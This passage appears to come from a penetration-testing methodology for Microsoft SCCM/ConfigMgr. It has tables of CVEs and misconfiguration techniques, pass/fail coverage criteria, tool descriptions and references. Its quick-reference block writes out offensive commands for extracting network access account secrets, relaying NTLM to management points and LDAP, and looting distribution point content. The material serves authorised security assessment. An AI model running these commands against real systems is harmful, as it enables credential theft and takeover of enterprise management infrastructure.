| MP HTTP without PKI (the enabler) | Medium | Configuration weakness; not a direct credential exposure but enables Phases 1, 3, 4 |
| MDT deployment share credentials | Medium–High | Cleartext credentials on accessible shares |

### 8.1 Known CVE quick table (verified)

| Component | CVE | Problem | Fixed |
|---|---|---|---|
| ConfigMgr ≤ 2403 | CVE-2024-43468 | Unauthenticated SQL injection in MP_Location service; CVSS 9.8 (NVD); CISA KEV | October 2024 Patch Tuesday |
| ConfigMgr 2503–2603 | CVE-2026-47301 | Broken authorization in AdminService REST API; chained with path traversal (CabSlip) + DLL proxying → SYSTEM on primary site server; public PoC | July 14, 2026 security update |
| MECM (older builds) | CVE-2022-37972 | Spoofing / authentication bypass in Endpoint Configuration Manager | September 2022 |

SCCM-specific note: the majority of SCCM attack surface is **misconfiguration, not CVEs**. The Misconfiguration Manager project documents 30+ techniques that exploit default or common settings, not software bugs. The CVE table above covers the patched vulnerabilities; the phase-by-phase methodology above covers the misconfiguration surface.

For CVE-2026-47301: researchers noted that additional weaknesses in the chain remained unpatched as of disclosure, with Microsoft planning further fixes in ConfigMgr 2609. Verify patch status against the Microsoft Security Update Guide before testing.

For CVE-2024-43468: CISA added this to the Known Exploited Vulnerabilities catalog on 2026-02-12. If the target runs ConfigMgr ≤ 2403 and the MP_Location endpoint is reachable, this is a Critical finding regardless of other hardening.

### 8.2 Misconfiguration Manager technique cross-reference

| Technique ID | Where tested here |
|---|---|
| RECON-1 (LDAP enumeration) | Phase 0.1 |
| CRED-1 (PXE boot media) | Phase 5.2 |
| CRED-2 (Policy request secrets) | Phase 1 |
| CRED-3 (WMI NAA extraction) | Phase 2.1 |
| CRED-4 (OBJECTS.DATA / CIM repository) | Phase 2.2 |
| CRED-6 (DP content looting) | Phase 5.1 |
| ELEVATE-2 (Client push NTLM coercion) | Phase 3.1 |
| TAKEOVER-5 (AdminService relay) | Phase 4.3 |
| TAKEOVER-8 (LDAP relay via WebClient) | Phase 3.2 |

### Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to disprove. A claim you attacked hard and could not break is evidence; a checklist you ticked is not.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A rogue device can register and pull secret policies over HTTP | MP refuses HTTP or requires PKI; registration returns error (Phase 1) |
| NAA credentials are extractable from a managed client | WMI class empty, OBJECTS.DATA contains no PolicySecret blobs, and no phantom NAAs remain (Phase 2) |
| Automatic client push authenticates to attacker-controlled hosts | Push is disabled or Kerberos-only; no NTLM auth arrives at listener (Phase 3) |
| A coerced NTLM session relays into the MP/DP HTTP applications | MP is HTTPS-only; relay attempt fails (Phase 4) |
| Distribution point content contains extractable credentials | DP shares empty or contain no credential material; PXE disabled or password-protected with strong password (Phase 5) |
| An extracted account reaches the site database with sysadmin | No extracted account authenticates to SQL, or all reach it without sysadmin (Phase 6) |
| The hierarchy is takeable from a single compromised site | No TAKEOVER preconditions are met; passive site does not exist; AdminService not reachable; LDAP signing enforced (Phase 6.2) |
| An unpatched CVE is exploitable on the target | ConfigMgr build is current; CVE-2024-43468 and CVE-2026-47301 endpoints return patched behavior (Phase 8.1) |

---

## Quick reference

```bash
# discovery
SharpSCCM.exe local siteinfo                       # on a client
python3 sccmhunter.py find -u u -p p -d lab.corp -dc-ip 198.51.100.10

# MP HTTP probe
curl -s -o /dev/null -w '%{http_code}' http://<MP>/ccm_system/request

# NAA extraction
SharpSCCM.exe local secrets -m wmi ; SharpSCCM.exe local secrets -m disk
python3 sccmhunter.py http -u u -p p -d lab.corp -dc-ip 198.51.100.10 -ldaps -auto
python3 sccmhunter.py dpapi -u u -p p -d lab.corp -dc-ip 198.51.100.10 -both

# relay
ntlmrelayx.py -t http://<MP> --keep-relaying -socks   # + SCCM attack modules
ntlmrelayx.py -t ldap://<DC> --escalate-user youruser  # WebClient variant

# DP content
Invoke-CMLootInventory -SCCMHost <DP> -OutFile inv.txt
python3 SCCMSecrets.py files --distribution-point http://<DP>

# AdminService
curl -sk -o /dev/null -w '%{http_code}' https://<MP>/AdminService/wmi/SMS_Site
```

## Tool mapping (prose)

**SharpSCCM** (Mayyhem/SharpSCCM) is the on-host C# workhorse — `local siteinfo`, `local secrets` (wmi/disk), `get secrets`, DDR triggers. **SCCMHunter** (Garrett Foster, SpecterOps) is the Python suite: `find` (AD discovery), `http` (rogue device + policy pull), `dpapi` (blob decryption), plus admin modules. **SCCMSecrets** (Synacktiv) does policy pulls and DP content extraction with explicit MP targeting; presented at SSTIC 2025. **Impacket's ntlmrelayx** carries SCCMPoliciesAttack and SCCMDPAttack for HTTP relays; **ghostsurf** packages the same flow. **SharpDPAPI**'s SCCM command decrypts NAA blobs with system masterkeys; **DPLoot** and **SystemDPAPIdump** do the same from Linux. **CMLoot** (WithSecure) inventories and bulk-downloads DP content via SMB. **PXEThief** / **pxethiefy** extract PXE boot media secrets. **ConfigManBearPig** (SpecterOps, 2026) is a BloodHound OpenGraph collector that maps every known SCCM hierarchy takeover path from an unprivileged domain context. Coercion primitives (PetitPotam and friends) and AD object creation (any domain user's machine quota, or Powermad's `New-MachineAccount`) supply the identities the MP endpoints consume. The [[mssql]] unit covers the site database; [[wsus]] often co-hosts on the same server.

## References

- SpecterOps, "Coercing NTLM Authentication from SCCM" (Apr 2022) — https://specterops.io/blog/2022/04/13/coercing-ntlm-authentication-from-sccm/
- SpecterOps, "Relaying NTLM Authentication from SCCM Clients" (Jun 2022) — https://specterops.io/blog/2022/06/30/relaying-ntlm-authentication-from-sccm-clients/
- SpecterOps, "The Phantom Credentials of SCCM: Why the NAA Won't Die" (Jun 2022) — https://specterops.io/blog/2022/06/28/the-phantom-credentials-of-sccm-why-the-naa-wont-die
- SpecterOps, "SCCM Hierarchy Takeover" (Sep 2023) — https://specterops.io/blog/2023/09/25/sccm-hierarchy-takeover/
- SpecterOps, "Misconfiguration Manager: Overlooked and Overprivileged" (Mar 2024) — https://specterops.io/blog/2024/03/05/misconfiguration-manager-overlooked-and-overprivileged/
- SpecterOps, "Rooting out Risky SCCM Configs with Misconfiguration Manager" (Apr 2024) — https://specterops.io/blog/2024/04/11/rooting-out-risky-sccm-configs-with-misconfiguration-manager/
- SpecterOps, "Misconfiguration Manager: Detection Updates" (Dec 2024) — https://specterops.io/blog/2024/12/16/misconfiguration-manager-detection-updates/
- SpecterOps, "I'd Like to Speak to Your Manager: Stealing Secrets with Management Point Relays" (Jul 2025) — https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/
- SpecterOps, "Misconfiguration Manager: Still Overlooked, Still Overprivileged" (Jun 2025) — https://specterops.io/blog/2025/06/26/misconfiguration-manager-still-overlooked-still-overprivileged/
- SpecterOps, "Wait, Why is my WebClient Started?: SCCM Hierarchy Takeover via NTLM Relay to LDAP" (Jan 2026) — https://specterops.io/blog/2026/01/14/wait-why-is-my-webclient-started-sccm-hierarchy-takeover-via-ntlm-relay-to-ldap/
- SpecterOps, "Introducing ConfigManBearPig" (Jan 2026) — https://specterops.io/blog/2026/01/13/introducing-configmanbearpig-a-bloodhound-opengraph-collector-for-sccm/
- SpecterOps, "ConfigManBearPig 2.0" (Aug 2026) — https://specterops.io/blog/2026/08/03/configmanbearpig-2-0/
- Misconfiguration Manager project (technique taxonomy) — https://docs.specterops.io/misconfiguration-manager-docs/README
- SCCMHunter documentation — https://docs.specterops.io/sccmhunter-docs/overview
- SharpSCCM documentation — https://docs.specterops.io/sharpsccm-docs/overview
- SharpSCCM repository — https://github.com/Mayyhem/SharpSCCM
- Misconfiguration Manager repository — https://github.com/subat0mik/Misconfiguration-Manager
- Synacktiv, "SCCMSecrets.py: exploiting SCCM policies distribution" (SSTIC 2025) — https://synacktiv.com/publications/sccmsecretspy-exploiting-sccm-policies-distribution-for-credentials-harvesting-initial
- Synacktiv, CVE-2024-43468 advisory — https://www.synacktiv.com/en/advisories/microsoft-configuration-manager-configmgr-2403-unauthenticated-sql-injections
- SCCMSecrets repository — https://github.com/synacktiv/SCCMSecrets
- Palo Alto Unit 42, "SCCM: Enterprise Backbone or Attack Vector?" (Sep 2025) — https://www.paloaltonetworks.com/blog/security-operations/sccm-enterprise-backbone-or-attack-vector/
- WithSecure, "Looting Microsoft Configuration Manager" (CMLoot) — https://labs.withsecure.com/publications/looting-microsoft-configuration-manager
- XM Cyber, "Potential for Remote Code Execution in Microsoft SCCM via Newly Discovered Exploit Chain" (CVE-2026-47301) — https://xmcyber.com/blog/potential-for-remote-code-execution-in-microsoft-sccm-via-newly-discovered-exploit-chain/
- NVD, CVE-2024-43468 — https://nvd.nist.gov/vuln/detail/cve-2024-43468
- MSRC, CVE-2024-43468 — https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2024-43468
- NVD, CVE-2026-47301 — https://nvd.nist.gov/vuln/detail/cve-2026-47301
- Microsoft Learn, Configuration Manager security documentation — https://learn.microsoft.com/mem/configmgr/core/plan-design/security/configure-security
